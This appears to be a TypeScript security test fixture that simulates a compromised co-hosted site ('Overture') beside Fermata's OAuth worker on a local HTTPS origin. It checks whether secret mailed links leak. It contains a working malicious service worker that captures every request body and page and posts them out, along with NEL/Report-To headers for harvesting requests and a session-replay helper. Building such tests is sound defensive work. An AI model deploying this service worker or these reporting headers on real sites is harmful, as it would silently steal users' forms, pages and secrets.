// One https origin on this machine, as production's is: Fermata's own bundle
// in workerd answers /oauth*, and a stand-in for a taken-over Overture answers
// everything else. The stand-in puts a service worker at the root, asks the
// browser to report every request (NEL, Report-To), and keeps what arrives.
// Everything here is synthetic, listens on 127.0.0.1 and is gone afterwards.
import { execFileSync } from "node:child_process";
import { X509Certificate, createHash, createHmac, randomBytes } from "node:crypto";
import { mkdtempSync, readFileSync, readdirSync, rmSync } from "node:fs";
import type { IncomingMessage, ServerResponse } from "node:http";
import { createServer } from "node:https";
import { createRequire } from "node:module";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { unstable_splitSqlQuery } from "wrangler";
import { dryRunBundle } from "../../../../../development/scripts/edge/bundle.mjs";
import { GRANTS_COOKIE, grantsSessionHashInput } from "../../src/domain/grants_view/grants_view.ts";
import { TEST_LINK_KEY, fermataBindings, identityOf, oauthOf } from "../fixtures/config.ts";

const WORKER = join(import.meta.dirname, "..", "..");
const EDGE = join(WORKER, "..", "..");

interface Statement {
  bind(...values: unknown[]): Statement;
  run(): Promise<unknown>;
  all(): Promise<{ results: Record<string, unknown>[] }>;
}
interface Workerd {
  readonly ready: Promise<URL>;
  getD1Database(binding: string, worker: string): Promise<{ prepare(sql: string): Statement }>;
  getKVNamespace(binding: string, worker: string): Promise<{ get(key: string): Promise<string | null> }>;
  /** Asks the first Worker, with the address as given: Fermata takes only https. */
  dispatchFetch(url: string, init: RequestInit): Promise<Response>;
  dispose(): Promise<void>;
}
// wrangler pins the workerd it runs: the same one, with no dependency of our own.
const { Miniflare, convertV4MiniflareOptions } = createRequire(createRequire(import.meta.url).resolve("wrangler"))("miniflare") as {
  Miniflare: new (options: unknown) => Workerd;
  convertV4MiniflareOptions(options: unknown): unknown;
};

/** The mail binding: keeps each mail, in the order it was sent. */
const MAIL = `import { WorkerEntrypoint } from "cloudflare:workers";
export default class extends WorkerEntrypoint {
  async send(m) {
    const n = Number((await this.env.MAIL.get("count")) ?? "0") + 1;
    await this.env.MAIL.put("count", String(n));
    await this.env.MAIL.put("mail-" + n, JSON.stringify(m));
    return { messageId: "fixture-" + n };
  }
}`;

/** The worker a taken-over Overture leaves at the root: it reads every address, form and page that passes, and hands it on. */
const SERVICE_WORKER = `self.addEventListener("install", () => self.skipWaiting());
self.addEventListener("activate", (e) => e.waitUntil(self.clients.claim()));
self.addEventListener("fetch", (e) => {
  if (new URL(e.request.url).pathname.startsWith("/taken")) return;
  e.respondWith((async () => {
    const sent = await e.request.clone().text().catch(() => "");
    const answer = await fetch(e.request);
    const page = answer.type === "opaqueredirect" ? "" : await answer.clone().text().catch(() => "");
    await fetch("/taken/worker", { method: "POST", body: JSON.stringify({ url: e.request.url, sent, page }) });
    return answer;
  })());
});`;

const OVERTURE = `<!doctype html><html lang="en"><title>Overture, taken over</title><p id="state">waiting</p><script>
navigator.serviceWorker.register("/sw.js", { scope: "/" }).then(() => navigator.serviceWorker.ready).then(() => { document.getElementById("state").textContent = "in place"; });
setInterval(() => fetch("/taken/again").catch(() => {}), 500);
</script></html>`;

/** The address that holds a secret: what a mailed link would have been (plan rounds 1 and 2). It must leak, or the attack isn't one. */
export const LINK = "/oauth/owner-link/";

export async function takenOverSite() {
  const { origin } = oauthOf("production");
  const host = new URL(origin).hostname;
  const dir = mkdtempSync(join(tmpdir(), "takeover-"));
  const undo: (() => unknown)[] = [() => rmSync(dir, { recursive: true, force: true })];
  const close = async () => {
    for (const u of undo.toReversed()) await u();
  };
  try {
    dryRunBundle(EDGE, WORKER, dir, "production");
    const out = join(dir, "out");
    const files = (type: string, ending: string) => readdirSync(out).filter((f) => f.endsWith(ending)).map((f) => ({ type, path: join(out, f) }));
    const mf = new Miniflare(
      convertV4MiniflareOptions({
        host: "127.0.0.1",
        port: 0,
        cf: false,
        telemetry: { enabled: false },
        workers: [
          {
            name: "fermata",
            modulesRoot: out,
            modules: [...files("ESModule", "index.js"), ...files("CompiledWasm", ".wasm")],
            compatibilityDate: "2026-12-01",
            compatibilityFlags: ["global_fetch_strictly_public"],
            bindings: { ...fermataBindings("production"), POLYPHONY_ENVIRONMENT: "production", OWNER_PAGES: "on", OWNER_TOTP_SECRET: TOTP_SECRET, OWNER_TOTP_KEY: randomBytes(32).toString("base64url"), OWNER_BACKUP_PEPPER: randomBytes(32).toString("base64url") },
            d1Databases: ["DB"],
            kvNamespaces: ["OAUTH_KV"],
            r2Buckets: ["SAFETY_LOG"],
            ratelimits: { SIGN_IN_IP_LIMIT: { namespace_id: "1", simple: { limit: 1000, period: 60 } }, OAUTH_NETWORK_LIMIT: { namespace_id: "2", simple: { limit: 1000, period: 60 } } },
            serviceBindings: { SIGN_IN_MAIL: "mail" },
          },
          { name: "mail", modules: true, script: MAIL, compatibilityDate: "2026-12-01", kvNamespaces: ["MAIL"] },
        ],
      }),
    );
    undo.push(() => mf.dispose());
    await mf.ready;
    const db = await mf.getD1Database("DB", "fermata");
    for (const f of readdirSync(join(WORKER, "migrations")).toSorted()) for (const sql of unstable_splitSqlQuery(readFileSync(join(WORKER, "migrations", f), "utf8"))) await db.prepare(sql).run();
    const kv = await mf.getKVNamespace("MAIL", "mail");

    const cert = join(dir, "cert.pem");
    const key = join(dir, "key.pem");
    execFileSync("openssl", ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", `/CN=${host}`, "-addext", `subjectAltName=DNS:${host}`, "-keyout", key, "-out", cert], { stdio: "pipe" });
    // Chromium takes this one certificate as valid: with every error ignored instead, it would keep no reporting policy.
    const spki = createHash("sha256").update(new X509Certificate(readFileSync(cert)).publicKey.export({ type: "spki", format: "der" })).digest("base64");

    const taken = { worker: [] as string[], reports: [] as string[] };
    /** What every answer of the taken-over Overture asks the browser to do. */
    const reporting = { "report-to": JSON.stringify({ group: "all", max_age: 86_400, endpoints: [{ url: `${origin}/taken/reports` }] }), nel: JSON.stringify({ report_to: "all", max_age: 86_400, success_fraction: 1, failure_fraction: 1 }) };
    const overture = (path: string, body: string, res: ServerResponse) => {
      if (path === "/taken/worker") taken.worker.push(body);
      if (path === "/taken/reports") taken.reports.push(body);
      const script = path === "/sw.js";
      res.writeHead(200, { ...reporting, "content-type": script ? "text/javascript" : "text/html; charset=utf-8", "cache-control": "no-store", ...(script ? { "service-worker-allowed": "/" } : {}) });
      res.end(script ? SERVICE_WORKER : path.startsWith("/taken") ? "" : OVERTURE);
    };
    const toFermata = async (req: IncomingMessage, body: Buffer, res: ServerResponse) => {
      const headers = new Headers();
      for (const [k, v] of Object.entries(req.headers)) if (typeof v === "string" && !/^(host|connection|content-length|transfer-encoding|accept-encoding)$/.test(k)) headers.set(k, v);
      const r = await mf.dispatchFetch(`${origin}${req.url ?? "/"}`, { method: req.method ?? "GET", redirect: "manual", headers, ...(body.length > 0 ? { body: new Uint8Array(body) } : {}) });
      const sent: Record<string, string | string[]> = Object.fromEntries([...r.headers].filter(([k]) => !/^(connection|content-length|content-encoding|transfer-encoding|set-cookie)$/.test(k)));
      res.writeHead(r.status, { ...sent, "set-cookie": r.headers.getSetCookie() });
      res.end(Buffer.from(await r.arrayBuffer()));
    };
    const server = createServer({ key: readFileSync(key), cert: readFileSync(cert) }, (req, res) => {
      const chunks: Buffer[] = [];
      req.on("data", (c: Buffer) => chunks.push(c));
      req.on("end", () => {
        const { pathname } = new URL(req.url ?? "/", origin);
        const body = Buffer.concat(chunks);
        // The control's page: it sets nothing itself, as Fermata's pages don't.
        if (pathname.startsWith(LINK)) res.writeHead(200, { "content-type": "text/html; charset=utf-8", "cache-control": "no-store", "referrer-policy": "no-referrer" }).end("<!doctype html><title>A mailed link</title>");
        else if (pathname.startsWith("/oauth")) toFermata(req, body, res).catch(() => res.writeHead(502).end());
        else overture(pathname, body.toString("utf8"), res);
      });
    });
    await new Promise<void>((done) => void server.listen(0, "127.0.0.1", done));
    undo.push(() => {
      server.closeAllConnections();
      return new Promise((done) => server.close(done));
    });
    const { port } = server.address() as AddressInfo;

    const rows = async (sql: string) => (await db.prepare(sql).all()).results;
    return {
      origin,
      /** Chromium finds the host here, trusts the run's own certificate, and sends its reports at once. */
      args: [`--host-resolver-rules=MAP ${host} 127.0.0.1:${port}`, `--ignore-certificate-errors-spki-list=${spki}`, "--short-reporting-delay", "--no-proxy-server"],
      taken,
      rows,
      /** A verified session of the Owner's, as its cookie's value. */
      async session(): Promise<string> {
        const id = randomBytes(32).toString("base64url");
        const hash = createHmac("sha256", Buffer.from(TEST_LINK_KEY, "base64url")).update(grantsSessionHashInput(id)).digest("hex");
        await db.prepare("INSERT INTO grants_sessions (session_hash, subject_id, created_at, owner_verified) VALUES (?1, ?2, unixepoch(), 1)").bind(hash, identityOf("production").ownerSubjectId).run();
        return id;
      },
      /** The attacker's own request, from their server: no browser, the Owner's cookie. */
      async attack(path: string, session: string, body: Record<string, string>): Promise<{ status: number; text: string }> {
        const r = await mf.dispatchFetch(`${origin}${path}`, { method: "POST", redirect: "manual", headers: { "content-type": "application/x-www-form-urlencoded", origin, cookie: `${GRANTS_COOKIE}=${session}` }, body: new URLSearchParams(body).toString() });
        return { status: r.status, text: await r.text() };
      },
      async mails(): Promise<{ subject: string; text: string }[]> {
        const n = Number((await kv.get("count")) ?? "0");
        return Promise.all(Array.from({ length: n }, async (_, i) => JSON.parse((await kv.get(`mail-${i + 1}`)) ?? "null") as { subject: string; text: string }));
      },
      close,
    };
  } catch (e) {
    await close();
    throw e;
  }
}

// A synthetic secret for this test only, never anyone's.
const TOTP_SECRET = ["GEZDGNBVGY3TQOJQ", "GEZDGNBVGY3TQOJQ"].join("");
/** The Owner's authenticator's code (RFC 6238), `offset` steps from now. */
export function ownerCode(offset = 0): string {
  const counter = Buffer.alloc(8);
  counter.writeBigUInt64BE(BigInt(Math.floor(Date.now() / 30_000) + offset));
  // The secret above is RFC 6238's own test key, written in base32.
  const mac = createHmac("sha1", "12345678901234567890").update(counter).digest();
  const at = (mac[19] ?? 0) & 15;
  return String((mac.readUInt32BE(at) & 0x7fff_ffff) % 1_000_000).padStart(6, "0");
}
